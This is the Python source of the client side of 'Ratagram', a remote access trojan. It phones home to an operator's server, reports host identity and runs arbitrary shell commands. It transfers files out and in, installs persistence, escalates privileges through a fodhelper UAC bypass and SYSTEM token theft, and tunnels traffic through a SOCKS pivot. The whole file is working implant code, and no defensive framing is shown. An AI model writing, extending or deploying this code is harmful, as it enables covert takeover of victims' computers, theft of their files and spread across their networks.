"""Ratagram client.

Configuration comes from the environment so no secret or host ever needs to be
edited into a file that might get committed:

    RATAGRAM_HOST   server address           (default 127.0.0.1)
    RATAGRAM_PORT   server port              (default 4444)
    RATAGRAM_TOKEN  shared secret, optional  (must match the server)
"""

import os
import platform
import random
import socket
import sys
import threading
import time
import uuid

import ratagram_persist as persist
import ratagram_privesc as privesc
import ratagram_tls
from ratagram_common import (
    ProtocolError,
    recv_file,
    recv_msg,
    run_command,
    safe_name,
    send_msg,
    stream_file,
)
from ratagram_pivot import PivotClient

HOST = os.environ.get("RATAGRAM_HOST", "127.0.0.1")
PORT = int(os.environ.get("RATAGRAM_PORT", "4444"))
TOKEN = os.environ.get("RATAGRAM_TOKEN", "")

CONNECT_TIMEOUT = 10.0
COMMAND_TIMEOUT = float(os.environ.get("RATAGRAM_CMD_TIMEOUT", "300"))
RECONNECT_MIN = 2.0
RECONNECT_MAX = 120.0

# Stable for the lifetime of this process, so the server can replace a stale
# session instead of accumulating duplicates when we reconnect.
CLIENT_ID = uuid.uuid4().hex

EXIT_MENU = "menu"
EXIT_KILL = "kill"
EXIT_LOST = "lost"


def get_mac():
    try:
        raw = uuid.getnode()
        octets = [format((raw >> shift) & 0xFF, "02x") for shift in range(0, 48, 8)]
        return ":".join(reversed(octets))
    except Exception:
        return "unknown"


def handshake(sock):
    send_msg(
        sock,
        {
            "id": CLIENT_ID,
            "host": socket.gethostname(),
            "mac": get_mac(),
            "user": os.environ.get("USER") or os.environ.get("USERNAME") or "unknown",
            "os": platform.system() or "unknown",
            "token": TOKEN,
        },
    )


def connect():
    """Open a C2 socket, with TLS when RATAGRAM_TLS is enabled.

    Used by the main loop and by every pivot stream, so both honour the same
    certificate pinning.
    """
    return ratagram_tls.connect(HOST, PORT, CONNECT_TIMEOUT)


def handle_download(sock, path):
    """Send a file to the operator: announce frame, then exactly N raw bytes."""
    path = os.path.expanduser(str(path or "").strip())
    if not os.path.isfile(path):
        send_msg(sock, {"type": "error", "text": "no such file: %s" % path})
        return
    try:
        size = os.path.getsize(path)
    except OSError as exc:
        send_msg(sock, {"type": "error", "text": "cannot stat %s: %s" % (path, exc)})
        return
    send_msg(sock, {"type": "file", "name": os.path.basename(path), "size": size})
    stream_file(sock, path, size)


def handle_upload(sock, name, size):
    """Receive a file from the operator into the current directory."""
    try:
        size = int(size)
    except (TypeError, ValueError):
        send_msg(sock, {"type": "error", "text": "invalid size"})
        return
    if size < 0:
        send_msg(sock, {"type": "error", "text": "invalid size"})
        return
    dest = safe_name(name)
    try:
        saved = recv_file(sock, size, dest)
    except (OSError, ProtocolError) as exc:
        send_msg(sock, {"type": "error", "text": "upload failed: %s" % exc})
        return
    send_msg(sock, {"type": "ok", "text": "saved %s (%d bytes)" % (saved, size)})


def handle_cd(sock, target):
    """Change directory and report the result; a bad path is no longer fatal."""
    target = str(target or "").strip()
    if not target:
        send_msg(sock, {"type": "out", "text": os.getcwd(), "code": 0, "truncated": False})
        return
    # cd .. at the filesystem root would raise; normalise it to a no-op
    candidate = os.path.dirname(os.getcwd()) if target == ".." else os.path.expanduser(target)
    try:
        os.chdir(candidate)
    except OSError as exc:
        send_msg(
            sock,
            {"type": "out", "text": "cd: %s" % exc, "code": 1, "truncated": False},
        )
        return
    send_msg(sock, {"type": "out", "text": os.getcwd(), "code": 0, "truncated": False})


def shell(sock):
    """Serve commands until the operator disconnects or kills us."""
    handshake(sock)
    while True:
        msg = recv_msg(sock)
        if msg is None:
            return EXIT_LOST  # clean EOF: reconnect instead of spinning
        if not isinstance(msg, dict):
            raise ProtocolError("command frame must be an object")

        action = msg.get("cmd")

        if action == "kill":
            # Actually stop. The old code closed the socket and then reconnected
            # two seconds later, so "kill" was cosmetic.
            return EXIT_KILL

        if action == "end":
            return EXIT_MENU

        if action == "persist":
            handle_persist(sock, msg)
            continue

        if action == "privesc":
            handle_privesc(sock, msg)
            continue

        if action == "pivot":
            handle_pivot(sock, msg)
            continue

        if action == "download":
            handle_download(sock, msg.get("path"))
            continue

        if action == "upload":
            handle_upload(sock, msg.get("name"), msg.get("size"))
            continue

        if action == "cd":
            handle_cd(sock, msg.get("path"))
            continue

        if action != "sh":
            send_msg(sock, {"type": "error", "text": "unknown command %r" % (action,)})
            continue

        line = msg.get("line")
        if not isinstance(line, str) or not line.strip():
            send_msg(sock, {"type": "out", "text": "", "code": 0, "truncated": False})
            continue

        # Keep `cd` as a first-class persistent action, matching the original UI.
        stripped = line.strip()
        if stripped == "cd" or stripped == "cd ..":
            handle_cd(sock, ".." if stripped == "cd .." else "")
            continue
        if stripped.startswith("cd "):
            handle_cd(sock, stripped[3:])
            continue

        text, code, truncated = run_command(line, timeout=COMMAND_TIMEOUT)
        send_msg(sock, {"type": "out", "text": text, "code": code, "truncated": truncated})


def handle_persist(sock, msg):
    """Install, inspect or remove persistence."""
    action = msg.get("action") or "install"
    name = msg.get("name") or persist.DEFAULT_NAME
    try:
        if action == "status":
            text = persist.format_status(name)
            ok = True
        elif action == "uninstall":
            results = persist.uninstall(name)
            text = "\n".join("%-10s %s  %s" % (method, "OK" if good else "FAIL", note)
                             for method, good, note in results)
            ok = all(good for _, good, _ in results)
        else:
            method = msg.get("method") or "auto"
            if method == "auto":
                results = persist.install_best(name)
            else:
                # install() returns (ok, message); install_best() returns
                # (method, ok, message) triples. Normalise here or the report
                # formatting below unpacks two values into three and raises
                # *after* the entry has already been written.
                installed, note = persist.install(method, name)
                results = [(method, installed, note)]
            text = "\n".join("%-10s %s  %s" % (m, "OK" if good else "FAIL", note)
                             for m, good, note in results)
            ok = any(good for _, good, _ in results)
    except Exception as exc:  # noqa: BLE001 - never drop the session on a module error
        send_msg(sock, {"type": "error", "text": "persist failed: %s" % exc})
        return
    send_msg(sock, {"type": "out", "text": text, "code": 0 if ok else 1,
                    "truncated": False})


def handle_privesc(sock, msg):
    """Enumerate privileges, or actively elevate when explicitly asked."""
    action = msg.get("action") or "check"
    try:
        if action == "check":
            send_msg(sock, {"type": "out", "text": privesc.report(), "code": 0,
                            "truncated": False})
            return
        command = msg.get("command") or persist.launch_command()
        if action == "uac":
            ok, text = privesc.elevate_uac(
                command,
                msg.get("method") or "fodhelper",
                verify=bool(msg.get("verify", True)),
            )
        elif action == "token":
            ok, text = privesc.steal_system_token(command)
        else:
            send_msg(sock, {"type": "error", "text": "unknown privesc action %r" % (action,)})
            return
    except Exception as exc:  # noqa: BLE001
        send_msg(sock, {"type": "error", "text": "privesc failed: %s" % exc})
        return
    send_msg(sock, {"type": "out", "text": text, "code": 0 if ok else 1,
                    "truncated": False})


_pivot_client = None
_pivot_guard = threading.Lock()


def handle_pivot(sock, msg):
    """Start or stop the SOCKS/forward tunnel back to the operator."""
    global _pivot_client
    action = msg.get("action") or "start"
    with _pivot_guard:
        if action == "start":
            if _pivot_client is not None and _pivot_client.is_alive():
                send_msg(sock, {"type": "ok", "text": "pivot already running"})
                return
            _pivot_client = PivotClient(connect, CLIENT_ID, TOKEN)
            _pivot_client.start()
            send_msg(sock, {"type": "ok", "text": "pivot control channel starting"})
            return
        if action in ("stop", "end"):
            if _pivot_client is not None:
                _pivot_client.stop()
                _pivot_client = None
                send_msg(sock, {"type": "ok", "text": "pivot stopped"})
            else:
                send_msg(sock, {"type": "ok", "text": "pivot was not running"})
            return
    send_msg(sock, {"type": "error", "text": "unknown pivot action %r" % (action,)})


def backoff(attempt):
    """Exponential backoff with jitter so a fleet cannot hammer the server in lockstep."""
    delay = min(RECONNECT_MAX, RECONNECT_MIN * (2 ** max(0, attempt - 1)))
    return delay * (0.75 + random.random() * 0.5)


def main():
    # A persistence entry plus a manual start must not give two live agents.
    # RATAGRAM_INSTANCE names the mutex so two *distinct* implants can coexist on
    # one host, while two copies of the same implant still collapse into one.
    lock = persist.SingleInstance(
        os.environ.get("RATAGRAM_INSTANCE") or persist.DEFAULT_NAME)
    if not lock.acquire():
        return
    try:
        attempt = 0
        while True:
            sock = None
            try:
                sock = connect()
                attempt = 0  # only reset after a real connection, not a bare TCP accept
                outcome = shell(sock)
            except (OSError, ProtocolError, ratagram_tls.TLSError):
                outcome = EXIT_LOST
            finally:
                if sock is not None:
                    try:
                        sock.close()
                    except OSError:
                        pass

            if outcome == EXIT_KILL:
                sys.exit(0)
            if outcome == EXIT_MENU:
                # Operator parked us; do not reconnect on our own.
                sys.exit(0)

            attempt += 1
            time.sleep(backoff(attempt))
    finally:
        lock.release()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
